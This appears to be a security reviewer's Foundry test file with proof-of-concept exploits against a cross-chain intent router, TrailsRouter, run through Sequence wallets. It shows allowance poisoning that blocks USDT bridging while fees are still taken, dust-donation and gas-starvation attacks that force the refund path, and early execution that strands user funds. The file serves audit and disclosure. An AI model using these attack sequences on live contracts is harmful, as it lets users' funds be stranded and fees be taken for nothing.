// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

import "./DBase.sol";

/// Chain tests for reviewer D. Every flow runs through a REAL Sequence v3 wallet (Factory + Stage1Module,
/// Calls.execute, BaseSig) whose configuration commits to the intent payload, the real TrailsRouterShim and
/// the real TrailsRouter. Only out-of-scope externals (Multicall3 copy, tokens, bridge, vault) are stand-ins.
contract DChainTest is DBase {
    uint256 constant DEPOSIT = 1_000e6;
    uint256 constant FEE = 5e6;

    // ------------------------------------------------------------------
    // Documented origin leg (FLOW.md 1/5) for a Tether-style token
    //  #0 wallet approves the router for the pull          (revert on error)
    //  #1 shim -> router.pullAmountAndExecute -> Multicall3 [token.approve(bridge), bridge.bridge]  (ignore)
    //  #2 validateOpHashAndSweep(token, feeCollector)      (ignore)
    //  #3 refundAndSweep(token, user, deposit, feeCollector) (onlyFallback)
    // ------------------------------------------------------------------
    function _originUsdt(address recipient) internal view returns (WCall[] memory c) {
        IMulticall3.Call3Value[] memory m = new IMulticall3.Call3Value[](2);
        m[0] = IMulticall3.Call3Value(
            address(usdt), false, 0, abi.encodeWithSignature("approve(address,uint256)", address(bridge), DEPOSIT)
        );
        m[1] = IMulticall3.Call3Value(
            address(bridge), false, 0, abi.encodeCall(MockBridge.bridge, (address(usdt), DEPOSIT, recipient))
        );
        bytes memory inner = abi.encodeCall(TrailsRouter.pullAmountAndExecute, (address(usdt), DEPOSIT, _mc(m)));

        c = new WCall[](4);
        c[0] = WCall(
            address(usdt), 0, abi.encodeWithSignature("approve(address,uint256)", address(router), DEPOSIT), false, false, 1
        );
        c[1] = WCall(address(shim), 0, _shimData(inner, 0), true, false, 0);
        c[2] = WCall(
            address(router),
            0,
            abi.encodeCall(TrailsRouter.validateOpHashAndSweep, (bytes32(0), address(usdt), feeCollector)),
            true,
            false,
            0
        );
        c[3] = WCall(
            address(router),
            0,
            abi.encodeCall(TrailsRouter.refundAndSweep, (address(usdt), recipient, DEPOSIT, feeCollector)),
            true,
            true,
            1
        );
    }

    /// D-01. One permissionless call to the shared router (execute -> Multicall3 in ROUTER context) leaves a
    /// 1-wei USDT allowance router->bridge. From then on the documented "token approvals" step of every
    /// user's origin leg reverts (USDT forbids non-zero -> non-zero approve), so every USDT intent falls into
    /// the failure path: nothing is bridged and the fee is still taken.
    function test_D01_routerAllowancePoisoning_blocksUsdtOriginLeg_feeStillTaken() public {
        // ---- control: an honest intent works before the attack
        address alice = makeAddr("alice");
        WCall[] memory ca = _originUsdt(alice);
        address wa = _deployIntent(ca);
        usdt.mint(wa, DEPOSIT + FEE);
        (bool ok,) = _exec(relayer, wa, ca, 0);
        assertTrue(ok);
        assertEq(bridge.bridged(alice), DEPOSIT, "control: bridged");
        assertEq(usdt.balanceOf(feeCollector), FEE, "control: fee");
        assertEq(usdt.allowance(address(router), address(bridge)), 0, "control: allowance fully consumed");

        // ---- attack: any EOA, no funds, one call
        IMulticall3.Call3Value[] memory p = new IMulticall3.Call3Value[](1);
        p[0] = IMulticall3.Call3Value(
            address(usdt), false, 0, abi.encodeWithSignature("approve(address,uint256)", address(bridge), 1)
        );
        vm.prank(attacker);
        router.execute(_mc(p));
        assertEq(usdt.allowance(address(router), address(bridge)), 1, "poisoned allowance");
        assertEq(usdt.balanceOf(attacker), 0);

        // ---- every later user: origin leg fails, refund path runs, fee is charged for nothing
        for (uint256 i = 0; i < 3; i++) {
            address victim = makeAddr(string(abi.encodePacked("victim", vm.toString(i))));
            WCall[] memory cv = _originUsdt(victim);
            address wv = _deployIntent(cv);
            usdt.mint(wv, DEPOSIT + FEE);
            uint256 feeBefore = usdt.balanceOf(feeCollector);

            (ok,) = _exec(relayer, wv, cv, 0);
            assertTrue(ok, "intent tx itself succeeds (fallback path)");

            assertEq(bridge.bridged(victim), 0, "nothing bridged");
            assertEq(usdt.balanceOf(victim), DEPOSIT, "victim only gets the deposit back on origin");
            assertEq(usdt.balanceOf(feeCollector) - feeBefore, FEE, "fee taken although nothing was done");
            assertEq(usdt.balanceOf(wv), 0);
            // the poison is not consumed by the failed attempt: it stays for the next user
            assertEq(usdt.allowance(address(router), address(bridge)), 1, "still poisoned");
        }
    }

    // ------------------------------------------------------------------
    // Seen items (observations, not claims)
    // ------------------------------------------------------------------

    /// FLOW.md literal origin leg: wallet approves exactly the deposit, shim -> pullAndExecute (pulls balanceOf).
    function _originUsdcPullAll(address recipient) internal view returns (WCall[] memory c) {
        IMulticall3.Call3Value[] memory m = new IMulticall3.Call3Value[](2);
        m[0] = IMulticall3.Call3Value(address(usdc), false, 0, abi.encodeCall(usdc.approve, (address(bridge), DEPOSIT)));
        m[1] = IMulticall3.Call3Value(
            address(bridge), false, 0, abi.encodeCall(MockBridge.bridge, (address(usdc), DEPOSIT, recipient))
        );
        bytes memory inner = abi.encodeCall(TrailsRouter.pullAndExecute, (address(usdc), _mc(m)));
        c = new WCall[](4);
        c[0] = WCall(address(usdc), 0, abi.encodeCall(usdc.approve, (address(router), DEPOSIT)), false, false, 1);
        c[1] = WCall(address(shim), 0, _shimData(inner, 0), true, false, 0);
        c[2] = WCall(
            address(router),
            0,
            abi.encodeCall(TrailsRouter.validateOpHashAndSweep, (bytes32(0), address(usdc), feeCollector)),
            true,
            false,
            0
        );
        c[3] = WCall(
            address(router),
            0,
            abi.encodeCall(TrailsRouter.refundAndSweep, (address(usdc), recipient, DEPOSIT, feeCollector)),
            true,
            true,
            1
        );
    }

    /// D-S01: with an exact approval, a 1-wei donation to the origin intent wallet makes pullAndExecute
    /// (which pulls balanceOf(msg.sender)) exceed the allowance, so the origin leg fails and falls back.
    function test_DS01_dustDonation_breaksPullAndExecute_whenApprovalIsExact() public {
        WCall[] memory c = _originUsdcPullAll(user);
        address w = _deployIntent(c);
        usdc.mint(w, DEPOSIT);

        usdc.mint(attacker, 1);
        vm.prank(attacker);
        usdc.transfer(w, 1);

        (bool ok,) = _exec(relayer, w, c, 0);
        assertTrue(ok);
        assertEq(bridge.bridged(user), 0, "bridge never reached");
        assertEq(usdc.balanceOf(user), DEPOSIT, "refunded on origin");
        assertEq(usdc.balanceOf(feeCollector), 1, "the dust goes to the fee collector");
    }

    /// Destination leg (FLOW.md 2/6): #0 injectAndCall(vault.deposit) (ignore), #1 sweep(user) (onlyFallback).
    function _dest() internal view returns (WCall[] memory c) {
        bytes memory cd = abi.encodeCall(MockVault.deposit, (address(usdc), uint256(PH), user));
        c = new WCall[](2);
        c[0] = WCall(
            address(router),
            0,
            abi.encodeCall(TrailsRouter.injectAndCall, (address(usdc), address(vault), cd, 4 + 32, PH)),
            true,
            false,
            0
        );
        c[1] = WCall(address(router), 0, abi.encodeCall(TrailsRouter.sweep, (address(usdc), user)), true, true, 1);
    }

    /// D-S02: executed before the bridged funds arrive, the destination payload "succeeds" (injectAndCall
    /// reverts NoTokensToSweep and is ignored; sweep of a zero balance is a silent no-op), the nonce is
    /// consumed, and the funds that arrive afterwards cannot be moved by the intent any more.
    function test_DS02_executionBeforeFundsArrive_consumesIntent_lateFundsStay() public {
        WCall[] memory c = _dest();
        address w = _deployIntent(c);

        (bool ok,) = _exec(attacker, w, c, 0); // anyone holding the payload
        assertTrue(ok, "empty execution succeeds");

        usdc.mint(w, DEPOSIT); // bridge fill lands afterwards

        (ok,) = _exec(relayer, w, c, 0);
        assertFalse(ok, "payload can not be executed again (BadNonce)");
        assertEq(usdc.balanceOf(w), DEPOSIT, "funds sit in the single-use intent wallet");
        assertEq(vault.deposits(user), 0);
        assertEq(usdc.balanceOf(user), 0);
    }

    /// D-S03: same end state when a 1-wei donation is what the executor sees as "funds arrived":
    /// injectAndCall happily deposits 1 wei, the fallback sweep is skipped, the real fill is left behind.
    function test_DS03_dustTriggeredExecution_deposits1Wei_realFillLeftBehind() public {
        WCall[] memory c = _dest();
        address w = _deployIntent(c);

        usdc.mint(attacker, 1);
        vm.prank(attacker);
        usdc.transfer(w, 1);

        (bool ok,) = _exec(relayer, w, c, 0); // relayer reacts to the balance change
        assertTrue(ok);
        assertEq(vault.deposits(user), 1, "1 wei deposited for the user");

        usdc.mint(w, DEPOSIT); // real bridge fill
        (ok,) = _exec(relayer, w, c, 0);
        assertFalse(ok);
        assertEq(usdc.balanceOf(w), DEPOSIT);
    }

    /// Native origin leg: #0 shim{value: DEP} -> pullAndExecute(0) -> bridge; #1 validate+sweep; #2 refundAndSweep.
    function _originEth(uint256 dep, address feeTo) internal view returns (WCall[] memory c) {
        IMulticall3.Call3Value[] memory m = new IMulticall3.Call3Value[](1);
        m[0] = IMulticall3.Call3Value(
            address(bridge), false, dep, abi.encodeCall(MockBridge.bridge, (address(0), dep, user))
        );
        bytes memory inner = abi.encodeCall(TrailsRouter.pullAndExecute, (address(0), _mc(m)));
        c = new WCall[](3);
        c[0] = WCall(address(shim), 0, _shimData(inner, dep), true, false, 0);
        c[1] = WCall(
            address(router),
            0,
            abi.encodeCall(TrailsRouter.validateOpHashAndSweep, (bytes32(0), address(0), feeTo)),
            true,
            false,
            0
        );
        c[2] = WCall(
            address(router), 0, abi.encodeCall(TrailsRouter.refundAndSweep, (address(0), user, dep, feeTo)), true, true, 1
        );
    }

    /// D-S04: gas starvation. Anyone who has the payload (e.g. copied from the relayer's pending tx) can
    /// submit it with a gas limit under which the bridge step runs out of gas; the ignored failure arms the
    /// fallback and the 1/64 gas kept by each frame pays for refundAndSweep. Feasible only for heavy routes.
    function test_DS04_gasStarvation_forcesRefundPath_onHeavyRoute() public {
        uint256 dep = 1 ether;
        uint256 fee = 0.01 ether;
        WCall[] memory c = _originEth(dep, feeCollector);
        address w = _deployIntent(c);
        vm.deal(w, dep + fee);

        uint256 found;
        uint256 burnUsed;
        uint256[3] memory burns = [uint256(1_000), 5_000, 15_000];
        for (uint256 b = 0; b < burns.length && found == 0; b++) {
            bridge.setBurn(burns[b]);
            for (uint256 g = 150_000; g <= 6_000_000; g += 10_000) {
                uint256 snap = vm.snapshotState();
                (bool ok,) = _exec(attacker, w, c, g);
                bool forced = ok && bridge.bridged(user) == 0 && user.balance == dep;
                vm.revertToState(snap);
                if (forced) {
                    found = g;
                    burnUsed = burns[b];
                    break;
                }
            }
            emit log_named_uint("burn iterations tried", burns[b]);
            emit log_named_uint("  gas cap that forces fallback (0 = none)", found);
        }
        // measure what the honest execution of that route costs
        uint256 g0 = gasleft();
        uint256 snap2 = vm.snapshotState();
        (bool ok2,) = _exec(relayer, w, c, 0);
        uint256 honestGas = g0 - gasleft();
        assertTrue(ok2);
        assertEq(bridge.bridged(user), dep);
        vm.revertToState(snap2);
        emit log_named_uint("honest execution gas of the forced route", honestGas);

        assertGt(found, 0, "a gas cap exists that forces the fallback");
        (bool ok3,) = _exec(attacker, w, c, found);
        assertTrue(ok3);
        assertEq(bridge.bridged(user), 0, "bridge step starved");
        assertEq(user.balance, dep, "refund");
        assertEq(feeCollector.balance, fee, "fee charged for nothing");
        emit log_named_uint("burn iterations of forced route", burnUsed);
    }

    /// D-S05: when the success-path fee sweep itself fails (collector cannot receive), the ignored failure
    /// arms refundAndSweep on a SUCCESSFUL origin leg: the user is bridged and also gets the fee back.
    function test_DS05_feeSweepFailure_runsRefundOnSuccessPath() public {
        uint256 dep = 1 ether;
        uint256 fee = 0.01 ether;
        address badCollector = address(new RejectEth());
        WCall[] memory c = _originEth(dep, badCollector);
        address w = _deployIntent(c);
        vm.deal(w, dep + fee);

        (bool ok,) = _exec(relayer, w, c, 0);
        assertTrue(ok);
        assertEq(bridge.bridged(user), dep, "bridged");
        assertEq(user.balance, fee, "fallback refund ran after a successful leg: user got the fee");
        assertEq(badCollector.balance, 0);
    }

    /// sound: the wallet's storage slot 0 (where Tstorish keeps _tstoreSupport, read in wallet context by the
    /// sstore-fallback build) stays zero across intent executions, so there is no collision with wallet state.
    function test_sound_walletSlot0_untouched() public {
        WCall[] memory c = _originEth(1 ether, feeCollector);
        address w = _deployIntent(c);
        vm.deal(w, 1.01 ether);
        assertEq(vm.load(w, bytes32(0)), bytes32(0));
        (bool ok,) = _exec(relayer, w, c, 0);
        assertTrue(ok);
        assertEq(vm.load(w, bytes32(0)), bytes32(0));
        assertEq(feeCollector.balance, 0.01 ether);
    }

    /// D-S06: only ONE onlyFallback call runs after a failure (Calls resets errorFlag once the first fallback
    /// succeeds) and refundAndSweep handles one token, so a wallet holding token + native on a failed origin
    /// leg gets only the first asset refunded; the second fallback is skipped.
    function test_DS06_secondFallbackSkipped_secondAssetNotRefunded() public {
        WCall[] memory base = _originUsdcPullAll(user);
        WCall[] memory c = new WCall[](5);
        for (uint256 i = 0; i < 4; i++) c[i] = base[i];
        c[4] = WCall(
            address(router), 0, abi.encodeCall(TrailsRouter.refundAndSweep, (address(0), user, 1 ether, feeCollector)), true, true, 1
        );
        address w = _deployIntent(c);
        usdc.mint(w, DEPOSIT);
        vm.deal(w, 1 ether);
        usdc.mint(attacker, 1);
        vm.prank(attacker);
        usdc.transfer(w, 1); // any cause of origin failure; here the D-S01 dust

        (bool ok,) = _exec(relayer, w, c, 0);
        assertTrue(ok);
        assertEq(usdc.balanceOf(user), DEPOSIT, "token refunded");
        assertEq(user.balance, 0, "native NOT refunded");
        assertEq(w.balance, 1 ether, "native left in the consumed intent wallet");
    }
}

contract RejectEth {
    receive() external payable {
        revert("no eth");
    }
}
